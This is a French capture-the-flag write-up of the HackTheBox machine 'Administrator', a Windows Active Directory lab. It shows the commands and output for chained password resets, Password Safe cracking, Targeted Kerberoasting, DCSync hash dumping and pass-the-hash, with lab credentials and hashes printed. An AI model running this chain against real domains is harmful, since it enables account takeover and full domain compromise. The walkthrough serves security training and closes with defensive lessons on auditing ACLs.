---
title: "Administrator — HackTheBox Writeup"
date: 2026-03-24
description: "Writeup de la box Administrator (Medium/Windows) sur HackTheBox : Active Directory, ForceChangePassword en cascade, Password Safe + Targeted Kerberoasting + DCSync."
tags: ["HackTheBox", "HTB", "Medium", "Windows", "Active Directory", "BloodHound", "ForceChangePassword", "Password Safe", "Targeted Kerberoasting", "DCSync", "Privilege Escalation"]
---
 
## Introduction
 
Administrator est une box Windows de difficulté Medium sur HackTheBox. Il s'agit d'un scénario *assume breach* dans lequel on dispose dès le départ des credentials d'un utilisateur du domaine (`Olivia:ichliebedich`). La box expose un contrôleur de domaine Active Directory ainsi qu'un service FTP. La chaîne d'exploitation repose sur l'enchaînement de plusieurs `ForceChangePassword` identifiés via BloodHound pour pivoter d'utilisateur en utilisateur, l'extraction d'un fichier Password Safe via FTP, un Targeted Kerberoasting et finalement un DCSync pour compromettre le domaine.
 
---
 
## Reconnaissance
 
### Scan Nmap
 
    nmap -Pn -sV -sC 10.129.8.16
 
    PORT     STATE SERVICE       VERSION
    21/tcp   open  ftp           Microsoft ftpd
    53/tcp   open  domain?
    88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
    135/tcp  open  msrpc         Microsoft Windows RPC
    139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
    389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb0.)
    445/tcp  open  microsoft-ds?
    464/tcp  open  kpasswd5?
    593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
    636/tcp  open  tcpwrapped
    3268/tcp open  ldap          Microsoft Windows Active Directory LDAP
    3269/tcp open  tcpwrapped
    Service Info: Host: DC; OS: Windows
 
On identifie un contrôleur de domaine **DC.administrator.htb** avec l'ensemble des services AD classiques, ainsi qu'un service **FTP** (port 21) qui n'est pas habituel sur un DC.
 
On ajoute le domaine au fichier `/etc/hosts` :
 
    echo "10.129.8.16 administrator.htb dc.administrator.htb" | sudo tee -a /etc/hosts
 
### Énumération SMB
 
Avec les credentials fournis, on liste les partages disponibles :
 
    nxc smb 10.129.8.16 -u Olivia -p 'ichliebedich' --shares
 
    SMB    10.129.8.16    445    DC    [+] administrator.htb\Olivia:ichliebedich
    SMB    10.129.8.16    445    DC    Share           Permissions     Remark
    SMB    10.129.8.16    445    DC    -----           -----------     ------
    SMB    10.129.8.16    445    DC    ADMIN$                          Remote Admin
    SMB    10.129.8.16    445    DC    C$                              Default share
    SMB    10.129.8.16    445    DC    IPC$            READ            Remote IPC
    SMB    10.129.8.16    445    DC    NETLOGON        READ            Logon server share
    SMB    10.129.8.16    445    DC    SYSVOL          READ            Logon server share
 
Aucun partage non standard n'est exposé, mais les credentials sont valides.
 
### Énumération des utilisateurs
 
    nxc smb 10.129.8.16 -u Olivia -p 'ichliebedich' --users
 
    SMB    10.129.8.16    445    DC    Administrator      Built-in account for administering the computer/domain
    SMB    10.129.8.16    445    DC    Guest              Built-in account for guest access to the computer/domain
    SMB    10.129.8.16    445    DC    krbtgt             Key Distribution Center Service Account
    SMB    10.129.8.16    445    DC    olivia
    SMB    10.129.8.16    445    DC    michael
    SMB    10.129.8.16    445    DC    benjamin
    SMB    10.129.8.16    445    DC    emily
    SMB    10.129.8.16    445    DC    ethan
    SMB    10.129.8.16    445    DC    alexander
    SMB    10.129.8.16    445    DC    emma
 
On récupère ainsi la liste des comptes du domaine, qui servira pour les attaques ciblées par la suite.
 
### Test d'accès FTP
 
On tente une connexion FTP avec les credentials d'`Olivia` :
 
    ftp 10.129.8.16
 
    Name (10.129.8.16:chic0s): Olivia
    331 Password required
    Password:
    530 User cannot log in, home directory inaccessible.
    ftp: Login failed
 
Le compte n'a pas de répertoire personnel sur le service FTP. On note ce service pour plus tard avec d'autres credentials.
 
---
 
## Foothold
 
### Collecte BloodHound
 
On collecte les données du domaine pour identifier des chemins d'attaque :
 
    bloodhound-python -u Olivia -p 'ichliebedich' \
      -d administrator.htb -dc dc.administrator.htb \
      -ns 10.129.8.16 -c All
 
![BloodHound : données collectées](/images/administrator-bloodhound-collect.png)
 
On marque `Olivia` comme *Owned* et on examine les objets qu'elle contrôle.
 
### Chaîne ForceChangePassword
 
L'analyse BloodHound révèle une chaîne de droits `ForceChangePassword` qui forme un graphe de pivots successifs :
 
![BloodHound : chemin Olivia vers Michael puis Benjamin](/images/administrator-bloodhound-path.png)
 
Le droit **ForceChangePassword** permet de réinitialiser le mot de passe d'un utilisateur sans connaître le mot de passe actuel. C'est un droit puissant qui s'apparente à une compromission directe du compte cible. Ici, la chaîne est la suivante : `Olivia` peut réinitialiser le mot de passe de `Michael`, qui peut à son tour réinitialiser celui de `Benjamin`.
 
### Pivot vers Michael
 
`Olivia` peut réinitialiser le mot de passe de `Michael` :
 
    bloodyAD -u Olivia -p 'ichliebedich' -d administrator.htb \
      --host 10.129.8.16 set password michael 'NewPass123!'
 
    [+] Password changed successfully!
 
On vérifie que le nouveau mot de passe fonctionne :
 
    nxc smb 10.129.8.16 -u michael -p 'NewPass123!' --shares
 
    SMB    10.129.8.16    445    DC    [+] administrator.htb\michael:NewPass123!
 
### Pivot vers Benjamin
 
![BloodHound : Michael ForceChangePassword Benjamin](/images/administrator-bloodhound-michael-benjamin.png)
 
Même opération depuis `Michael` vers `Benjamin` :
 
    bloodyAD -u michael -p 'NewPass123!' -d administrator.htb \
      --host 10.129.8.16 set password benjamin 'NewPass456!'
 
    [+] Password changed successfully!
 
On vérifie :
 
    nxc smb 10.129.8.16 -u benjamin -p 'NewPass456!' --shares
 
    SMB    10.129.8.16    445    DC    [+] administrator.htb\benjamin:NewPass456!
 
### Récupération du fichier Password Safe via FTP
 
![BloodHound : compte Benjamin](/images/administrator-bloodhound-benjamin.png)
 
Contrairement à `Olivia`, le compte `Benjamin` peut se connecter au FTP :
 
    ftp 10.129.8.16
 
    Name (10.129.8.16:chic0s): benjamin
    331 Password required
    Password:
    230 User logged in.
    ftp> ls
    10-05-24  09:13AM                  952 Backup.psafe3
    ftp> get Backup.psafe3
 
On récupère un fichier `Backup.psafe3`, qui est une base de données chiffrée de l'application **Password Safe**.
 
### Cracking du fichier Password Safe
 
Le format Password Safe v3 correspond au mode hashcat **5200** :
 
    hashcat -m 5200 Backup.psafe3 /usr/share/wordlists/rockyou.txt
 
    Backup.psafe3:tekieromucho
 
    Status...........: Cracked
 
Le mot de passe maître est `tekieromucho`. Une fois la base ouverte, on récupère trois jeux de credentials :
 
- `alexander:UrkIbagoxMyUGw0aPlj9B0AXSea4Sw`
- `emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb`
- `emma:WwANQWnmJnGV07WQN8bMS7FMAbjNur`
> 💡 Password Safe est un gestionnaire de mots de passe open source (`.psafe3` est son format chiffré v3). Sa présence sur un partage accessible est un classique des audits AD : un administrateur stocke ses credentials dans un coffre, mais la protection ne tient que par la robustesse du mot de passe maître.
 
### Validation des credentials
 
On teste chaque jeu de credentials contre SMB :
 
    nxc smb 10.129.8.16 -u alexander -p 'UrkIbagoxMyUGw0aPlj9B0AXSea4Sw'
    [-] administrator.htb\alexander:... STATUS_LOGON_FAILURE
 
    nxc smb 10.129.8.16 -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
    [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb
 
    nxc smb 10.129.8.16 -u emma -p 'WwANQWnmJnGV07WQN8bMS7FMAbjNur'
    [-] administrator.htb\emma:... STATUS_LOGON_FAILURE
 
Seul le compte `emily` est utilisable.
 
---
 
## User
 
On se connecte via WinRM avec les credentials d'`emily` :
 
    evil-winrm -i 10.129.8.16 -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
 
🚩 **User flag obtenu.**
 
---
 
## Privilege Escalation
 
### Identification d'un GenericWrite sur Ethan
 
On reprend l'analyse BloodHound depuis le compte `emily` :
 
![BloodHound : Emily GenericWrite Ethan](/images/administrator-bloodhound-emily-ethan.png)
 
`emily` dispose d'un **GenericWrite** sur l'utilisateur `ethan`. Ce droit permet de modifier la plupart des attributs de l'objet AD cible, y compris l'attribut `servicePrincipalName`, ce qui ouvre la voie à une attaque de **Targeted Kerberoasting**.
 
### Targeted Kerberoasting : principe
 
Le Kerberoasting classique consiste à demander des tickets TGS pour les comptes de service ayant un SPN, puis à cracker hors-ligne la portion chiffrée avec le hash NT du compte. La variante **Targeted Kerberoasting** s'applique à un compte qui n'a *pas* de SPN à l'origine : si on dispose d'un GenericWrite sur ce compte, on peut lui ajouter un SPN factice, demander un TGS, puis (idéalement) restaurer l'attribut.
 
### Ajout d'un SPN factice sur Ethan
 
    bloodyAD -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' -d administrator.htb \
      --host 10.129.8.16 set object ethan servicePrincipalName \
      -v 'fake/dc.administrator.htb'
 
    [+] ethan's servicePrincipalName has been updated
 
### Récupération du TGS et cracking
 
On lance le Kerberoasting sur le compte `ethan` désormais éligible :
 
    nxc ldap 10.129.8.16 -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb' \
      --kerberoasting ethan.hash
 
    LDAP    10.129.8.16    389    DC    [+] administrator.htb\emily:UXLCI5iETUsIBoFVTj8yQFKoHjXmb
    LDAP    10.129.8.16    389    DC    [*] sAMAccountName: ethan, memberOf: [], pwdLastSet: 2024-10-12 22:52:14
    LDAP    10.129.8.16    389    DC    $krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb\ethan*$0789...
 
On crack le hash TGS avec hashcat :
 
    hashcat -m 13100 ethan.hash /usr/share/wordlists/rockyou.txt
 
    ethan : limpbizkit
 
    Status...........: Cracked
 
Le mot de passe d'`ethan` est `limpbizkit`.
 
### DCSync via Ethan
 
On teste les privilèges du compte `ethan` en tentant un dump des secrets du domaine :
 
    secretsdump.py administrator.htb/ethan:'limpbizkit'@10.129.8.16
 
    [*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
    [*] Using the DRSUAPI method to get NTDS.DIT secrets
    Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
    Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
    krbtgt:502:aad3b435b51404eeaad3b435b51404ee:1181ba47d45fa2c76385a82409cbfaf6:::
    administrator.htb\olivia:1108:...:fbaa3e2294376dc0f5aeb6b41ffa52b7:::
    administrator.htb\michael:1109:...:25451b15eeabfa492d9a18442a6e914b:::
    administrator.htb\benjamin:1110:...:16328a509e025ad3cef7d45c885092fe:::
    administrator.htb\emily:1112:...:eb200a2583a88ace2983ee5caa520f31:::
    administrator.htb\ethan:1113:...:5c2b9f97e0620c3d307de85a93179884:::
    [*] Kerberos keys grabbed
    [*] Cleaning up...
 
`ethan` dispose des privilèges **DS-Replication-Get-Changes** et **DS-Replication-Get-Changes-All**, ce qui permet de réaliser un **DCSync** et d'extraire l'intégralité des hashes du domaine, y compris celui du compte `Administrator`.
 
> 💡 Le DCSync exploite le protocole de réplication AD (DRSUAPI) : un attaquant disposant des bons droits de réplication peut se faire passer pour un contrôleur de domaine et demander une synchronisation des secrets, sans aucun accès interactif au DC.
 
### Pass-the-Hash en tant qu'Administrator
 
On utilise le hash NT de l'administrateur pour s'authentifier via WinRM :
 
    evil-winrm -i 10.129.8.16 -u administrator -H 3dc553ce4b9fd20bd016e098d2d2fd2e
 
🚩 **Root flag obtenu.**
 
---
 
## Conclusion
 
Cette box Medium illustre une chaîne d'attaque Active Directory complète qui s'appuie uniquement sur la mauvaise distribution des droits ACL :
 
1. **Chaîne ForceChangePassword** : pivots successifs `Olivia` vers `Michael` vers `Benjamin` via BloodyAD pour atteindre un compte ayant un accès FTP
2. **Password Safe** : récupération d'un fichier `.psafe3` via FTP et cracking du mot de passe maître pour extraire de nouveaux credentials
3. **Targeted Kerberoasting** : exploitation d'un GenericWrite pour ajouter un SPN factice sur `ethan` et récupérer son TGS
4. **DCSync** : utilisation des privilèges de réplication d'`ethan` pour extraire le hash NT de l'administrateur du domaine
5. **Pass-the-Hash** : authentification finale via le hash NT pour compromettre le DC
Points clés à retenir :
 
- Les droits `ForceChangePassword` distribués entre utilisateurs constituent une chaîne de compromission triviale et sont à auditer en priorité avec BloodHound
- Un fichier de coffre-fort de mots de passe (Password Safe, KeePass, etc.) déposé sur un partage accessible n'est protégé que par la robustesse de son mot de passe maître
- Le Targeted Kerberoasting transforme un GenericWrite sur un utilisateur en exécution de Kerberoasting, même si le compte cible n'a aucun SPN à l'origine
- Les privilèges de réplication (`DS-Replication-Get-Changes*`) accordés à un compte utilisateur standard équivalent à une compromission complète du domaine via DCSync